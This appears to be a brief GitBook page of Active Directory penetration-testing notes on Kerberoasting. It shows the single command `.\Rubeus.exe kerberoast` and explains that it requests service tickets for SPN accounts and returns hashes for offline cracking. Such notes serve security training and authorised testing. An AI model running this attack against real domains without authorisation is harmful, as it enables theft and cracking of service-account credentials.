---
description: >-
  Active Directory security notes for Kerberoasting with Rubeus, covering enumeration, Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and validation steps.
icon: ticket
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Kerberoasting with Rubeus

### Launch Kerberoast

From a user session, for example `user1`, we launch:

{% code overflow="wrap" %}
```bash
.\Rubeus.exe kerberoast
```
{% endcode %}

Rubeus requests TGS tickets for accounts with SPNs and returns hashes that can be cracked offline.

<figure><img src="../../.gitbook/assets/{655421C0-BD2F-40A7-A1CC-E95C5E25F2B4}.png" alt=""><figcaption></figcaption></figure>
